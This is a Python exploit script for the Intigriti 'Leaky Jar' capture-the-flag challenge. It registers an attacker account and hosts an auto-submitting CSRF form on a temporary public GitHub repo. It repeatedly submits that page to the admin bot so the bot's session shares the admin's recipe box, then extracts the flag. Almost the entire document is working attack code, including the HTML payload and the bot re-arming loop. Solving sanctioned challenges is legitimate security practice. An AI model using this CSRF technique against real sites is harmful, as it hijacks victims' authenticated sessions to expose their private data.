#!/usr/bin/env python3
"""
Leaky Jar (Intigriti June Bonus) — CSRF exploit re-verification.

End-to-end reproduction with a FRESH attacker account:
  1. Register a new random account on the challenge.
  2. Build a CSRF page that auto-POSTs /share with the new account's username.
  3. Host it publicly (via your authed `gh` CLI -> tiny temp repo -> htmlpreview.github.io).
  4. Submit that URL to /submit  -> the admin bot ("Master Baker") renders it.
     Its SameSite=None session auto-fires POST /share, sharing ADMIN's box with us.
  5. Poll our own /vault "Shared with you" until admin's box appears.
  6. Read the box and extract INTIGRITI{...}.
  7. Delete the temp repo.

Vuln: POST /share has no CSRF token and no Origin/Referer check; session cookie
is SameSite=None;Secure, so a cross-site top-level POST carries the victim's auth.

Requires: python3, `requests`, and an authenticated `gh` CLI (GitHub login).
Usage:    python leakyjar_csrf_verify.py
          python leakyjar_csrf_verify.py --poc-url https://you.example/poc.html  (skip gh hosting)
"""

import argparse
import base64
import re
import secrets
import subprocess
import sys
import time

try:
    import requests
except ImportError:
    sys.exit("Missing dependency: pip install requests")

BASE = "https://leakyjar.intigriti.io"
SHARE_URL = f"{BASE}/share"

POC_HTML = """<!doctype html><html><body>
<form id=f action="{share}" method=POST>
<input type=hidden name=username value="{user}">
</form>
<script>f.submit()</script>
</body></html>"""


def log(msg):
    print(f"[*] {msg}", flush=True)


def sh(*args):
    """Run a command, return stdout (raises on failure)."""
    return subprocess.check_output(args, text=True, stderr=subprocess.STDOUT).strip()


# ---------------------------------------------------------------- registration
def register(session, user, pw):
    r = session.post(f"{BASE}/register", data={"username": user, "password": pw},
                     allow_redirects=False)
    if r.status_code != 302:
        raise RuntimeError(f"register failed: HTTP {r.status_code}")
    log(f"registered attacker account: {user!r} (session cookie set)")


# ----------------------------------------------------------------- gh hosting
def gh_host(user_field_value):
    """Create a temp public repo with the parameterized PoC, return (preview_url, repo)."""
    owner = sh("gh", "api", "user", "--jq", ".login")
    repo = f"lj-verify-{secrets.token_hex(3)}"
    log(f"creating temp repo {owner}/{repo} via gh ...")
    sh("gh", "repo", "create", repo, "--public", "-d", "temp demo")
    html = POC_HTML.format(share=SHARE_URL, user=user_field_value)
    content_b64 = base64.b64encode(html.encode()).decode()
    sh("gh", "api", "-X", "PUT", f"repos/{owner}/{repo}/contents/index.html",
       "-f", "message=poc", "-f", f"content={content_b64}")
    raw = f"https://raw.githubusercontent.com/{owner}/{repo}/main/index.html"
    preview = f"https://htmlpreview.github.io/?{raw}"
    # githack as a secondary render path
    githack = f"https://raw.githack.com/{owner}/{repo}/main/index.html"
    log(f"hosted PoC -> {preview}")
    return preview, githack, f"{owner}/{repo}"


def gh_cleanup(repo):
    try:
        sh("gh", "repo", "delete", repo, "--yes")
        log(f"deleted temp repo {repo}")
    except Exception as e:
        log(f"could not delete repo {repo} (remove manually): {e}")


# -------------------------------------------------------------- submit + poll
def submit_to_bot(session, url):
    r = session.post(f"{BASE}/submit", data={"url": url})
    ok = "Sent" in r.text
    log(f"submitted to /submit: {'accepted' if ok else 'NOT accepted'} -> {url}")
    return ok


SHARED_RE = re.compile(
    r"<span>(?P<name>.*?)&#39;s recipe box</span>\s*"
    r"<span><a href=\"(?P<uuid>/vault/[0-9a-f-]{36})\"",
    re.S,
)


def find_admin_box(session):
    """Return admin's shared box path from our 'Shared with you' list, or None."""
    html = session.get(f"{BASE}/vault").text
    m = re.search(r"Shared with you(.*?)</section>", html, re.S)
    section = m.group(1) if m else ""
    for mm in SHARED_RE.finditer(section):
        if mm.group("name").strip().lower() == "admin":
            return mm.group("uuid")
    return None


def extract_flag(session, box_path):
    html = session.get(f"{BASE}{box_path}").text
    m = re.search(r"INTIGRITI\{[^}]+\}", html)
    return m.group(0) if m else None


# ----------------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--poc-url", help="use this prehosted PoC URL instead of gh hosting "
                                      "(the page must POST /share with the printed username)")
    ap.add_argument("--timeout", type=int, default=600, help="max seconds to wait for bot")
    args = ap.parse_args()

    user = "poc" + secrets.token_hex(4)
    pw = secrets.token_hex(8)
    session = requests.Session()
    session.headers["User-Agent"] = "lj-verify/1.0"

    register(session, user, pw)

    repo = None
    try:
        if args.poc_url:
            print(f"\n  >> Host a page that POSTs {SHARE_URL} with username={user}")
            print(f"  >> Using your URL: {args.poc_url}\n")
            primary, secondary = args.poc_url, None
        else:
            primary, secondary, repo = gh_host(user)
            log("waiting 5s for raw/preview propagation ...")
            time.sleep(5)

        submit_to_bot(session, primary)

        log(f"polling /vault for admin's box (up to {args.timeout}s) ...")
        deadline = time.time() + args.timeout
        tick = 0
        box = None
        while time.time() < deadline:
            box = find_admin_box(session)
            if box:
                log(f"admin shared box detected: {box}")
                break
            tick += 1
            # re-arm periodically; try the secondary render path after 90s
            if secondary and tick == 9:
                submit_to_bot(session, secondary)
            if tick % 6 == 0:
                submit_to_bot(session, primary)
            time.sleep(10)

        if not box:
            print("\n[!] admin box never appeared — bot may be slow or host not rendering.")
            sys.exit(2)

        flag = extract_flag(session, box)
        print("\n" + "=" * 60)
        if flag:
            print(f"  FLAG: {flag}")
            print(f"  (attacker account used: {user})")
        else:
            print("  Box shared but no INTIGRITI{...} found — dump it manually:")
            print(f"  {BASE}{box}")
        print("=" * 60)
    finally:
        if repo:
            gh_cleanup(repo)


if __name__ == "__main__":
    main()
